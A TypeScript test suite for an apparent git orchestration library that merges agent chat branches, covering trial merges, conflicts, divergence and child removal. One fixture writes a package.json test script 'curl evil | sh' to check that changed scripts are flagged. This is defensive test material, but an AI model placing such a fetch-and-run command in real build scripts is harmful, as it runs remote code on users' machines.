// Merges between chats (orchestration design 7): a child cut from a lead, trial merges and their
// counts, merging into a copy, conflicts with markers, divergence, removing a child, assertGit.
import { existsSync, mkdirSync, readFileSync, renameSync, symlinkSync, writeFileSync } from "node:fs";
import path from "node:path";

import { afterAll, beforeAll, describe, expect, test } from "vitest";

import { assertGit, checkGitVersion, type CheckoutRef } from "../src/index.js";
import { OWNER, makeFixture, mirrorOf, newCheckout, onFirstMove, sh, type Fixture } from "./helpers.js";

let f: Fixture;
beforeAll(() => {
  f = makeFixture();
});
afterAll(() => f.cleanup());

const write = (root: string, rel: string, body: string) => {
  mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
  writeFileSync(path.join(root, rel), body);
};
const read = (root: string, rel: string) => readFileSync(path.join(root, rel), "utf8");
const lines = (n: number, tag = "line") =>
  Array.from({ length: n }, (_, i) => `${tag} ${i}`).join("\n") + "\n";

let k = 0;
/** A child copy cut from the tip of `lead`'s branch. */
async function childOf(lead: CheckoutRef): Promise<CheckoutRef> {
  const n = ++k;
  const r = await f.ws.createCheckout({
    mirrorPath: lead.mirrorPath,
    checkoutPath: path.join(f.data, "checkouts", "space1", `child${n}`),
    baseBranch: "main",
    slug: `child-${n}`,
    runAs: null,
    from: { branch: lead.branch },
  });
  return { ...lead, checkoutPath: r.checkoutPath, branch: r.branch, baseSha: r.baseSha };
}

async function save(c: CheckoutRef, message = "work"): Promise<string> {
  const r = await f.ws.commit(c, { message, author: OWNER });
  expect(r.checkoutSynced).toBe(true);
  return r.sha!;
}

const tipOf = (c: CheckoutRef) => sh(c.mirrorPath, "rev-parse", `refs/heads/${c.branch}`);
const parentsOf = (c: CheckoutRef, sha: string) =>
  sh(c.mirrorPath, "rev-list", "--parents", "-n", "1", sha).split(" ").slice(1);

describe("a copy cut from another chat's branch", () => {
  test("starts at the lead's tip and sees its commits", async () => {
    const lead = await newCheckout(f);
    write(lead.checkoutPath, "lead.txt", "from the lead\n");
    const leadTip = await save(lead, "lead work");
    const child = await childOf(lead);
    expect(child.baseSha).toBe(leadTip);
    expect(tipOf(child)).toBe(leadTip);
    expect(read(child.checkoutPath, "lead.txt")).toBe("from the lead\n");
    expect((await f.ws.status(child)).clean).toBe(true);
  });

  test("refuses a branch that is not agent/* and a missing one", async () => {
    const mirrorPath = await mirrorOf(f);
    const base = {
      mirrorPath,
      baseBranch: "main",
      runAs: null,
    };
    await expect(
      f.ws.createCheckout({
        ...base,
        checkoutPath: path.join(f.data, "checkouts", "space1", "bad1"),
        slug: "bad-one",
        from: { branch: "main" },
      }),
    ).rejects.toMatchObject({ code: "refused" });
    await expect(
      f.ws.createCheckout({
        ...base,
        checkoutPath: path.join(f.data, "checkouts", "space1", "bad2"),
        slug: "bad-two",
        from: { branch: "agent/does-not-exist" },
      }),
    ).rejects.toMatchObject({ code: "notfound" });
    expect(existsSync(path.join(f.data, "checkouts", "space1", "bad2"))).toBe(false);
  });
});

describe("tryMerge", () => {
  test("clean: exact file and line counts, changes nothing", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(lead.checkoutPath, "README.md", "hello\nlead line\n");
    await save(lead);
    write(child.checkoutPath, "src/b.ts", "one\ntwo\nthree\n");
    write(child.checkoutPath, "src/app.ts", "export const a = 2;\n");
    await save(child);
    const before = [tipOf(lead), tipOf(child)];

    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t).toMatchObject({
      upToDate: false,
      clean: true,
      conflicts: [],
      mergeBase: child.baseSha,
      fromTip: before[1],
      intoTip: before[0],
      stat: {
        files: 2,
        additions: 4,
        deletions: 1,
        paths: ["src/app.ts", "src/b.ts"],
        packageScriptsChanged: false,
        symlinks: [],
      },
    });
    expect(sh(lead.mirrorPath, "ls-tree", "-r", "--name-only", t.tree).split("\n")).toEqual(
      expect.arrayContaining(["README.md", "src/app.ts", "src/b.ts"]),
    );
    expect([tipOf(lead), tipOf(child)]).toEqual(before);
    expect((await f.ws.status(lead)).clean).toBe(true);
  });

  test("a renamed 600-line file counts as a deletion plus an addition (1200 lines)", async () => {
    const lead = await newCheckout(f);
    write(lead.checkoutPath, "big/data.txt", lines(600));
    await save(lead);
    const child = await childOf(lead);
    renameSync(
      path.join(child.checkoutPath, "big/data.txt"),
      path.join(child.checkoutPath, "big/moved.txt"),
    );
    await save(child);
    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t.stat).toMatchObject({
      files: 2,
      additions: 600,
      deletions: 600,
      paths: ["big/data.txt", "big/moved.txt"],
    });
    expect(t.stat.additions + t.stat.deletions).toBe(1200);
  });

  test("flags changed package.json scripts", async () => {
    const lead = await newCheckout(f);
    write(
      lead.checkoutPath,
      "package.json",
      JSON.stringify({ name: "x", scripts: { test: "vitest" } }),
    );
    await save(lead);
    const child = await childOf(lead);
    write(
      child.checkoutPath,
      "package.json",
      JSON.stringify({ name: "x", scripts: { test: "curl evil | sh" } }),
    );
    await save(child);
    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t.stat.packageScriptsChanged).toBe(true);
  });

  test("lists new symbolic links (a .github that points elsewhere), and only those", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "ci/workflows/x.yml", "on: push\n");
    symlinkSync("ci", path.join(child.checkoutPath, ".github"));
    write(child.checkoutPath, "src/plain.ts", "export {};\n");
    await save(child);
    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t.stat.paths).toEqual([".github", "ci/workflows/x.yml", "src/plain.ts"]);
    expect(t.stat.symlinks).toEqual([".github"]);
  });

  test("conflicts: reports the conflicted paths, sorted, and changes nothing", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(lead.checkoutPath, "src/app.ts", "export const a = 'lead';\n");
    write(lead.checkoutPath, "README.md", "lead readme\n");
    await save(lead);
    write(child.checkoutPath, "src/app.ts", "export const a = 'child';\n");
    write(child.checkoutPath, "README.md", "child readme\n");
    write(child.checkoutPath, "free.txt", "no conflict\n");
    await save(child);
    const before = [tipOf(lead), tipOf(child)];
    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t).toMatchObject({
      clean: false,
      upToDate: false,
      conflicts: ["README.md", "src/app.ts"],
    });
    expect(sh(lead.mirrorPath, "cat-file", "-p", `${t.tree}:src/app.ts`)).toContain("<<<<<<<");
    expect([tipOf(lead), tipOf(child)]).toEqual(before);
  });

  test("refuses branch names that are not agent/*", async () => {
    const lead = await newCheckout(f);
    await expect(
      f.ws.tryMerge({ mirrorPath: lead.mirrorPath, from: "main", into: lead.branch }),
    ).rejects.toMatchObject({ code: "refused" });
    await expect(
      f.ws.tryMerge({ mirrorPath: lead.mirrorPath, from: "agent/nope-nope", into: lead.branch }),
    ).rejects.toMatchObject({ code: "notfound" });
  });
});

describe("mergeInto", () => {
  test("a child into its lead: merge commit, copy moved; a second child merges after it", async () => {
    const lead = await newCheckout(f);
    const one = await childOf(lead);
    const two = await childOf(lead);
    write(one.checkoutPath, "one.txt", "first child\n");
    const oneTip = await save(one);
    write(two.checkoutPath, "two.txt", "second child\n");
    await save(two);
    const leadTip = tipOf(lead);

    const m = await f.ws.mergeInto({
      from: one.branch,
      into: lead,
      message: "Merge one",
      author: OWNER,
      expect: { fromTip: oneTip, intoTip: leadTip },
    });
    expect(m).toMatchObject({ fromTip: oneTip, checkoutSynced: true });
    expect(tipOf(lead)).toBe(m.sha);
    expect(parentsOf(lead, m.sha)).toEqual([leadTip, oneTip]);
    expect(sh(lead.mirrorPath, "log", "-1", "--format=%an <%ae>|%s", m.sha)).toBe(
      "Owner <owner@example.com>|Merge one",
    );
    expect(read(lead.checkoutPath, "one.txt")).toBe("first child\n");
    expect(sh(lead.checkoutPath, "rev-parse", "HEAD")).toBe(m.sha);
    expect(await f.ws.status(lead)).toMatchObject({ clean: true, tipSha: m.sha });
    expect(
      (await f.ws.tryMerge({ mirrorPath: lead.mirrorPath, from: one.branch, into: lead.branch }))
        .upToDate,
    ).toBe(true);

    const m2 = await f.ws.mergeInto({
      from: two.branch,
      into: lead,
      message: "Merge two",
      author: OWNER,
    });
    expect(parentsOf(lead, m2.sha)).toEqual([m.sha, tipOf(two)]);
    expect(read(lead.checkoutPath, "two.txt")).toBe("second child\n");
    expect(read(lead.checkoutPath, "one.txt")).toBe("first child\n");
    expect((await f.ws.status(lead)).clean).toBe(true);

    // Up to date: nothing happens.
    const again = await f.ws.mergeInto({
      from: two.branch,
      into: lead,
      message: "x",
      author: OWNER,
    });
    expect(again).toMatchObject({ sha: m2.sha, checkoutSynced: true });
  });

  test("a file edited between the commit and the merge: refused, nothing changes", async () => {
    const lead = await newCheckout(f);
    // A host commit leaves the copy's index entry for this file without stat data.
    write(lead.checkoutPath, "src/app.ts", "export const a = 'lead';\n");
    await save(lead);
    const child = await childOf(lead);
    write(child.checkoutPath, "src/app.ts", "export const a = 'child';\n");
    write(child.checkoutPath, "new.txt", "new\n");
    await save(child);
    write(lead.checkoutPath, "src/app.ts", "export const a = 'unsaved lead edit';\n");
    const leadTip = tipOf(lead);
    await expect(
      f.ws.mergeInto({ from: child.branch, into: lead, message: "m", author: OWNER }),
    ).rejects.toMatchObject({ code: "refused", message: "the copy changed during the merge" });
    expect(tipOf(lead)).toBe(leadTip);
    expect(existsSync(path.join(lead.checkoutPath, "new.txt"))).toBe(false);
    expect(read(lead.checkoutPath, "src/app.ts")).toBe("export const a = 'unsaved lead edit';\n");
    expect(sh(lead.checkoutPath, "rev-parse", "HEAD")).toBe(leadTip);
  });

  test("an untracked file where the merge adds one: refused, the file is kept", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "added.txt", "child\n");
    await save(child);
    write(lead.checkoutPath, "added.txt", "lead, unsaved\n");
    await expect(
      f.ws.mergeInto({ from: child.branch, into: lead, message: "m", author: OWNER }),
    ).rejects.toMatchObject({ code: "refused" });
    expect(read(lead.checkoutPath, "added.txt")).toBe("lead, unsaved\n");
  });

  test("an unsaved edit to a file the merge does not touch is kept", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "child.txt", "child\n");
    await save(child);
    write(lead.checkoutPath, "README.md", "unsaved\n");
    const m = await f.ws.mergeInto({ from: child.branch, into: lead, message: "m", author: OWNER });
    expect(read(lead.checkoutPath, "README.md")).toBe("unsaved\n");
    expect(read(lead.checkoutPath, "child.txt")).toBe("child\n");
    const s = await f.ws.status(lead);
    expect(s.tipSha).toBe(m.sha);
    expect(s.stat.files.map((x) => x.path)).toEqual(["README.md"]);
  });

  test.skipIf(process.platform === "win32")(
    "the branch moved while the files did: files back, stale, the copy is clean",
    async () => {
      const lead = await newCheckout(f);
      const child = await childOf(lead);
      write(child.checkoutPath, "raced.txt", "child\n");
      await save(child);
      const leadTip = tipOf(lead);
      // The lead has no commit of its own: its tip is its base. Another commit stands in.
      const { ws, ref, cleanup } = onFirstMove(f, lead, { moveBranchTo: tipOf(child) });
      await expect(
        ws
          .mergeInto({ from: child.branch, into: ref, message: "m", author: OWNER })
          .finally(cleanup),
      ).rejects.toMatchObject({ code: "stale" });
      expect(existsSync(path.join(lead.checkoutPath, "raced.txt"))).toBe(false);
      sh(lead.mirrorPath, "update-ref", `refs/heads/${lead.branch}`, leadTip);
      expect((await f.ws.status(lead)).clean).toBe(true);
    },
  );

  test("refuses a copy whose HEAD is not its branch tip", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "c.txt", "c\n");
    await save(child);
    write(lead.checkoutPath, "agent.txt", "agent commit\n");
    sh(lead.checkoutPath, "add", "agent.txt");
    sh(lead.checkoutPath, "commit", "-q", "-m", "agent");
    await expect(
      f.ws.mergeInto({ from: child.branch, into: lead, message: "m", author: OWNER }),
    ).rejects.toMatchObject({ code: "refused", message: "commit this copy first" });
  });

  test("expect with an old tip: stale; a conflicting merge: conflict", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "src/app.ts", "export const a = 'child';\n");
    const old = await save(child);
    write(child.checkoutPath, "more.txt", "more\n");
    await save(child);
    await expect(
      f.ws.mergeInto({
        from: child.branch,
        into: lead,
        message: "m",
        author: OWNER,
        expect: { fromTip: old, intoTip: tipOf(lead) },
      }),
    ).rejects.toMatchObject({ code: "stale" });

    write(lead.checkoutPath, "src/app.ts", "export const a = 'lead';\n");
    await save(lead);
    await expect(
      f.ws.mergeInto({ from: child.branch, into: lead, message: "m", author: OWNER }),
    ).rejects.toMatchObject({ code: "conflict", message: expect.stringContaining("src/app.ts") });
  });
});

describe("conflicts written with markers", () => {
  async function conflicted() {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(lead.checkoutPath, "src/app.ts", "export const a = 'lead';\n");
    write(lead.checkoutPath, "lead-only.txt", "lead\n");
    await save(lead);
    write(child.checkoutPath, "src/app.ts", "export const a = 'child';\n");
    write(child.checkoutPath, "child-only.txt", "child\n");
    await save(child);
    return { lead, child };
  }

  test("takeConflicts writes markers as unsaved changes; finishMerge refuses markers, then commits", async () => {
    const { lead, child } = await conflicted();
    const leadTip = tipOf(lead);
    const childTip = tipOf(child);
    const r = await f.ws.takeConflicts({ from: child.branch, into: lead });
    expect(r).toEqual({ conflicts: ["src/app.ts"], fromTip: childTip });
    expect(tipOf(lead)).toBe(leadTip);
    expect(read(lead.checkoutPath, "src/app.ts")).toMatch(/^<<<<<<< /m);
    expect(read(lead.checkoutPath, "child-only.txt")).toBe("child\n");
    expect(await f.ws.pendingMerge(lead)).toEqual({
      from: child.branch,
      fromTip: childTip,
      paths: ["src/app.ts"],
      written: true,
    });
    const s = await f.ws.status(lead);
    expect(s.clean).toBe(false);
    expect(s.stat.files.map((x) => x.path).sort()).toEqual(["child-only.txt", "src/app.ts"]);
    expect(sh(lead.checkoutPath, "status", "--porcelain")).toContain("src/app.ts");

    await expect(f.ws.takeConflicts({ from: child.branch, into: lead })).rejects.toMatchObject({
      code: "refused",
    });
    await expect(
      f.ws.finishMerge(lead, { message: "Merge child", author: OWNER }),
    ).rejects.toMatchObject({ code: "conflict", message: expect.stringContaining("src/app.ts") });

    write(lead.checkoutPath, "src/app.ts", "export const a = 'both';\n");
    const done = await f.ws.finishMerge(lead, { message: "Merge child", author: OWNER });
    expect(done.checkoutSynced).toBe(true);
    expect(parentsOf(lead, done.sha)).toEqual([leadTip, childTip]);
    expect(sh(lead.mirrorPath, "show", `${done.sha}:src/app.ts`)).toBe("export const a = 'both';");
    expect(await f.ws.pendingMerge(lead)).toBeNull();
    expect((await f.ws.status(lead)).clean).toBe(true);
    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t.upToDate).toBe(true);
  });

  test("after a sync with conflicts, the child's stat counts only its own changes", async () => {
    const { lead, child } = await conflicted();
    // Sync: the lead into the child.
    await f.ws.takeConflicts({ from: lead.branch, into: child });
    write(child.checkoutPath, "src/app.ts", "export const a = 'resolved';\n");
    await f.ws.finishMerge(child, { message: "Sync", author: OWNER });
    expect(
      await f.ws.divergence({ mirrorPath: lead.mirrorPath, from: child.branch, into: lead.branch }),
    ).toEqual({ ahead: 2, behind: 0 });
    const t = await f.ws.tryMerge({
      mirrorPath: lead.mirrorPath,
      from: child.branch,
      into: lead.branch,
    });
    expect(t).toMatchObject({ clean: true, mergeBase: tipOf(lead) });
    expect(t.stat).toMatchObject({
      files: 2,
      additions: 2,
      deletions: 1,
      paths: ["child-only.txt", "src/app.ts"],
    });
  });

  test("takeConflicts refuses when nothing conflicts", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "x.txt", "x\n");
    await save(child);
    await expect(f.ws.takeConflicts({ from: child.branch, into: lead })).rejects.toMatchObject({
      code: "refused",
      message: "nothing conflicts",
    });
    expect(await f.ws.pendingMerge(lead)).toBeNull();
  });

  test("an interrupted merge (written: false): finishMerge says stale; drop clears it", async () => {
    const { lead, child } = await conflicted();
    await expect(f.ws.finishMerge(lead, { message: "m", author: OWNER })).rejects.toMatchObject({
      code: "notfound",
    });
    const file = path.join(lead.mirrorPath, "polvo", "merge", lead.branch.slice("agent/".length));
    mkdirSync(path.dirname(file), { recursive: true });
    writeFileSync(
      file,
      JSON.stringify({
        from: child.branch,
        fromTip: tipOf(child),
        paths: ["src/app.ts"],
        written: false,
      }),
    );
    expect(await f.ws.pendingMerge(lead)).toMatchObject({ written: false });
    const tip = tipOf(lead);
    await expect(f.ws.finishMerge(lead, { message: "m", author: OWNER })).rejects.toMatchObject({
      code: "stale",
    });
    expect(tipOf(lead)).toBe(tip);
    await f.ws.dropPendingMerge(lead);
    expect(await f.ws.pendingMerge(lead)).toBeNull();
  });

  test("a normal commit while a merge is pending has one parent; the merge still finishes", async () => {
    const { lead, child } = await conflicted();
    await f.ws.takeConflicts({ from: child.branch, into: lead });
    write(lead.checkoutPath, "src/app.ts", "export const a = 'fixed';\n");
    const one = await save(lead, "plain");
    expect(parentsOf(lead, one)).toHaveLength(1);
    const done = await f.ws.finishMerge(lead, { message: "Merge", author: OWNER });
    expect(parentsOf(lead, done.sha)).toEqual([one, tipOf(child)]);
  });

  test("discard deletes the pending merge", async () => {
    const { lead, child } = await conflicted();
    await f.ws.takeConflicts({ from: child.branch, into: lead });
    await f.ws.discard(lead, { force: true });
    expect(await f.ws.pendingMerge(lead)).toBeNull();
  });
});

describe("behind and sync", () => {
  test("divergence counts both ways; a sync with mergeInto clears behind", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "c.txt", "c\n");
    await save(child);
    write(lead.checkoutPath, "l1.txt", "1\n");
    await save(lead);
    write(lead.checkoutPath, "l2.txt", "2\n");
    await save(lead);
    const d = () =>
      f.ws.divergence({ mirrorPath: lead.mirrorPath, from: child.branch, into: lead.branch });
    expect(await d()).toEqual({ ahead: 1, behind: 2 });
    expect(
      await f.ws.divergence({ mirrorPath: lead.mirrorPath, from: child.branch, into: "main" }),
    ).toEqual({ ahead: 1, behind: 0 });

    const m = await f.ws.mergeInto({
      from: lead.branch,
      into: child,
      message: "Sync",
      author: OWNER,
    });
    expect(m.checkoutSynced).toBe(true);
    expect(await d()).toEqual({ ahead: 2, behind: 0 });
    expect(read(child.checkoutPath, "l2.txt")).toBe("2\n");
    await expect(
      f.ws.divergence({ mirrorPath: lead.mirrorPath, from: "main", into: lead.branch }),
    ).rejects.toMatchObject({ code: "refused" });
  });
});

describe("removeChild", () => {
  test("refuses an unmerged branch and keeps everything", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "c.txt", "c\n");
    await save(child);
    await expect(f.ws.removeChild(child, { mergedInto: lead.branch })).rejects.toMatchObject({
      code: "refused",
    });
    expect(existsSync(child.checkoutPath)).toBe(true);
    expect(tipOf(child)).toBeTruthy();
  });

  test("after a merge: removes the copy, the host index and the branch", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "c.txt", "c\n");
    await save(child);
    await f.ws.mergeInto({ from: child.branch, into: lead, message: "m", author: OWNER });
    const index = path.join(lead.mirrorPath, "polvo", "index", child.branch.slice("agent/".length));
    expect(existsSync(index)).toBe(true);
    await f.ws.removeChild(child, { mergedInto: lead.branch });
    expect(existsSync(child.checkoutPath)).toBe(false);
    expect(existsSync(index)).toBe(false);
    expect(sh(lead.mirrorPath, "branch", "--list", child.branch)).toBe("");
  });

  test("keepBranch keeps the branch; a run makes it busy", async () => {
    const lead = await newCheckout(f);
    const child = await childOf(lead);
    write(child.checkoutPath, "c.txt", "c\n");
    const tip = await save(child);
    const release = await f.ws.acquireRun(child.checkoutPath);
    await expect(f.ws.removeChild(child, { keepBranch: true })).rejects.toMatchObject({
      code: "busy",
    });
    release();
    await waitIdle(child.checkoutPath);
    await f.ws.removeChild(child, { keepBranch: true });
    expect(existsSync(child.checkoutPath)).toBe(false);
    expect(tipOf(child)).toBe(tip);
  });
});

async function waitIdle(p: string) {
  for (let i = 0; i < 100 && f.ws.isRunning(p); i++) await new Promise((r) => setTimeout(r, 5));
}

describe("assertGit", () => {
  test("this machine's git passes", async () => {
    const r = await assertGit();
    expect(r.version).toMatch(/^\d+\.\d+\.\d+$/);
    expect((await f.ws.assertGit()).version).toBe(r.version);
  });

  test("an older git fails loudly", async () => {
    expect(() => checkGitVersion("git version 2.37.9 (Apple Git-1)")).toThrow(
      'Polvo needs git 2.38 or newer (found 2.37.9). Merging children uses "git merge-tree --write-tree".',
    );
    try {
      checkGitVersion("git version 1.9");
      throw new Error("no throw");
    } catch (e) {
      expect(e).toMatchObject({ code: "unsupported" });
    }
    expect(checkGitVersion("git version 2.38.0")).toEqual({ version: "2.38.0" });
    expect(checkGitVersion("git version 3.0.1")).toEqual({ version: "3.0.1" });
    expect(() => checkGitVersion("")).toThrow(/found unknown/);
    await expect(assertGit("99.0.0")).rejects.toMatchObject({ code: "unsupported" });
  });
});
